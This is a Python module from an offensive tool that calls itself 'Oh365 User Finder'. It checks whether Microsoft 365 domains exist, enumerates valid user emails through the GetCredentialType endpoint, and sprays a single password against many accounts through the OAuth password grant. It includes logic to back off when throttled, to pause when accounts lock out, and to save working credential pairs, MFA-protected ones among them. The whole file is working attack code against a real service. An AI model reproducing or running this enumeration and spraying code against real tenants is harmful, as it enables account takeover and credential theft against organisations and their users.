"""Domain checks, email enumeration, and password spray runners."""

from __future__ import annotations

import csv
import json
import sys
import time
from typing import Any, Iterable, List
from urllib.parse import urlencode

from colorama import Fore, Style

from .classify import classify_enum_response, classify_spray_response
from .http_client import (
    MS_CREDENTIAL_URL,
    PUBLIC_CLIENT_ID,
    TOKEN_RESOURCE,
    TOKEN_URL,
    RequestError,
    create_session,
    request_json,
)

info = Fore.YELLOW + Style.BRIGHT
fail = Fore.RED + Style.BRIGHT
close = Style.RESET_ALL
success = Fore.GREEN + Style.BRIGHT

THROTTLE_BACKOFF_SECONDS = 60
EXTENDED_BACKOFF_SECONDS = 600
THROTTLE_STREAK_LIMIT = 5


def _pause_between_requests(args) -> None:
    if args.timeout is not None:
        time.sleep(args.timeout)


def _write_text_results(path: str, rows: Iterable[str]) -> None:
    with open(path, "w", encoding="utf-8", newline="") as handle:
        for row in rows:
            handle.write(f"{row}\n")


def _write_csv_results(path: str, fieldnames: List[str], rows: List[dict]) -> None:
    with open(path, "w", encoding="utf-8", newline="") as handle:
        writer = csv.DictWriter(handle, fieldnames=fieldnames)
        writer.writeheader()
        for row in rows:
            writer.writerow(row)


def _print_scan_complete() -> None:
    print(info + f"\n[info] Scan completed at {time.ctime()}" + close)


def _summarize_valid(counter: int, noun: str) -> None:
    if counter == 0:
        print(fail + f"\n[-] There were no valid {noun} found. [-]" + close)
    elif counter == 1:
        print(info + f"\n[info] Oh365 User Finder discovered one valid {noun}." + close)
    else:
        print(
            info
            + f"\n[info] Oh365 User Finder discovered {counter} valid {noun}.\n"
            + close
        )
    _print_scan_complete()


def enum_domain(args) -> None:
    domain_name = args.domain
    print(info + f"[info] Checking if the {domain_name} exists...\n" + close)
    session = create_session()
    url = "https://login.microsoftonline.com/getuserrealm.srf"
    try:
        response = request_json(
            session,
            "GET",
            url,
            params={"login": f"user@{domain_name}"},
        )
        payload = response.json()
    except (RequestError, ValueError, json.JSONDecodeError) as exc:
        print(fail + f"[error] Domain check failed: {exc}" + close)
        return

    namespace = payload.get("NameSpaceType")
    if args.verbose:
        print(domain_name, response.status_code, payload)

    if namespace == "Managed":
        print(
            success
            + f"[success] The listed domain {domain_name} exists. Domain is Managed.\n"
            + close
        )
    elif namespace == "Federated":
        print(
            success
            + f"[success] The listed domain {domain_name} exists. Domain is Federated.\n"
            + close
        )
    else:
        print(
            fail
            + f"[info] The listed domain {domain_name} does not exist.\n"
            + close
        )
    _print_scan_complete()


def _credential_type_payload(email: str) -> dict:
    """Build a GetCredentialType body that matches the real login page.

    IsOtherIdpSupported is required. Without it ESTS returns IfExistsResult=1
    ("not found") for accounts whose credential lives in another Microsoft IDP
    (passwordless / consumer), even though the account exists. With it those
    accounts correctly return 5 (ExistsInOtherMicrosoftIDP).
    """
    return {
        "Username": email,
        "IsOtherIdpSupported": True,
    }


def _check_email(session, email: str, args) -> Any:
    """POST GetCredentialType for one email, retrying the same name on throttle."""
    throttle_streak = 0
    while True:
        try:
            response = request_json(
                session,
                "POST",
                MS_CREDENTIAL_URL,
                json_body=_credential_type_payload(email),
            )
            outcome = classify_enum_response(response.text)
        except (RequestError, ValueError) as exc:
            print(fail + f"[error] {email}: {exc}" + close)
            return None

        if args.verbose:
            # Never dump secrets; email enum has none, but keep output bounded.
            print("\n", email, response.status_code, outcome, "\n")

        if outcome.kind != "throttled":
            return outcome

        throttle_streak += 1
        if throttle_streak >= THROTTLE_STREAK_LIMIT:
            print(
                fail
                + "\n[warn] O365 returned five consecutive throttled responses."
                + close
            )
            print(
                info
                + f"[info] Sleeping {EXTENDED_BACKOFF_SECONDS // 60} minutes before retrying {email}."
                + close
            )
            time.sleep(EXTENDED_BACKOFF_SECONDS)
            throttle_streak = 0
        else:
            wait_for = args.timeout if args.timeout is not None else THROTTLE_BACKOFF_SECONDS
            print(
                fail
                + f"\n[warn] Throttled response for {email}. Retrying the same name in {wait_for} seconds.\n"
                + close
            )
            time.sleep(wait_for)
        # Retry the same email; do not also apply the inter-request pause here.


def _handle_enum_outcome(email: str, outcome, results: List[dict]) -> bool:
    """Print one enum result. Returns True when the address counts as valid."""
    if outcome is None:
        return False

    if outcome.kind == "desktop_sso":
        print(info + f"[!] {email:51}  Result -  {outcome.message}" + close)
        results.append({"email": email, "result": outcome.kind, "detail": outcome.message})
        return False
    if outcome.kind == "invalid":
        print(fail + f"[-] {email:51}  Result - {outcome.message}" + close)
        results.append({"email": email, "result": outcome.kind, "detail": outcome.message})
        return False
    if outcome.kind == "valid":
        print(success + f"[+] {email:51}  Result - {outcome.message}" + close)
        results.append({"email": email, "result": outcome.kind, "detail": outcome.message})
        return True

    print(info + f"[?] {email:51}  Result - {outcome.message}" + close)
    results.append({"email": email, "result": outcome.kind, "detail": outcome.message})
    return False


def single_email(args) -> None:
    session = create_session()
    results: List[dict] = []
    outcome = _check_email(session, args.email, args)
    is_valid = _handle_enum_outcome(args.email, outcome, results)
    _persist_enum_outputs(args, results, valid_only=True)
    _summarize_valid(1 if is_valid else 0, "login account")


def email_list(args) -> None:
    session = create_session()
    results: List[dict] = []
    counter = 0

    with open(args.read, encoding="utf-8") as input_emails:
        for line in input_emails:
            email = line.strip()
            if not email or email.startswith("#"):
                continue
            outcome = _check_email(session, email, args)
            if _handle_enum_outcome(email, outcome, results):
                counter += 1
            _pause_between_requests(args)

    _persist_enum_outputs(args, results, valid_only=True)
    _summarize_valid(counter, "login accounts" if counter != 1 else "login account")


def _persist_enum_outputs(args, results: List[dict], valid_only: bool = True) -> None:
    valid_emails = [row["email"] for row in results if row["result"] == "valid"]
    if args.write is not None:
        _write_text_results(args.write, valid_emails if valid_only else [r["email"] for r in results])
    if args.csv is not None:
        rows = [r for r in results if (not valid_only) or r["result"] == "valid"]
        _write_csv_results(args.csv, ["email", "result", "detail"], rows)


def _token_form(email: str, password: str) -> str:
    return urlencode(
        {
            "grant_type": "password",
            "password": password,
            "client_id": PUBLIC_CLIENT_ID,
            "username": email,
            "resource": TOKEN_RESOURCE,
            "client_info": "1",
            "scope": "openid",
        }
    )


def pwspray(args) -> None:
    session = create_session()
    results: List[dict] = []
    credential_counter = 0
    lockout_counter = 0

    with open(args.elist, encoding="utf-8") as input_emails:
        for line in input_emails:
            email = line.strip()
            if not email or email.startswith("#"):
                continue

            try:
                response = request_json(
                    session,
                    "POST",
                    TOKEN_URL,
                    data=_token_form(email, args.password),
                )
            except RequestError as exc:
                print(fail + f"[error] {email}: {exc}" + close)
                results.append(
                    {
                        "email": email,
                        "result": "request_error",
                        "detail": str(exc),
                        "code": "",
                    }
                )
                _pause_between_requests(args)
                continue

            outcome = classify_spray_response(response.text)
            if args.verbose:
                print("\n", email, response.status_code, outcome.kind, outcome.code, "\n")

            color = success if outcome.counts_as_credential else (
                fail if outcome.kind in {"invalid_credentials", "account_not_found"} else info
            )
            marker = "[+]" if outcome.counts_as_credential else (
                "[-]" if outcome.kind in {"invalid_credentials", "account_not_found"} else "[!]"
            )
            print(color + f"{marker} {email:44} Result - {outcome.message}" + close)

            if outcome.counts_as_credential:
                credential_counter += 1

            results.append(
                {
                    "email": email,
                    "result": outcome.kind,
                    "detail": outcome.message,
                    "code": outcome.code or "",
                }
            )

            if outcome.kind == "locked_out":
                lockout_counter += 1
                if lockout_counter >= 3:
                    if args.lockout is not None:
                        wait_seconds = args.lockout * 60
                        print(
                            info
                            + f"[!] Three lockouts detected. Waiting {args.lockout} minute(s) (--lockout).\n"
                            + close
                        )
                        time.sleep(wait_seconds)
                        lockout_counter = 0
                    else:
                        print(
                            info
                            + "[!] Warning - three lockouts detected. "
                            "Pass --lockout <minutes> to pause automatically.\n"
                            + close
                        )
                        lockout_counter = 0

            _pause_between_requests(args)

    if args.write is not None:
        creds = [r["email"] for r in results if r["result"] in {"valid_password", "mfa_required", "mfa_enrollment"}]
        _write_text_results(args.write, creds)
    if args.csv is not None:
        _write_csv_results(
            args.csv,
            ["email", "result", "detail", "code"],
            results,
        )

    _summarize_valid(
        credential_counter,
        "credential pair" if credential_counter == 1 else "credential pairs",
    )
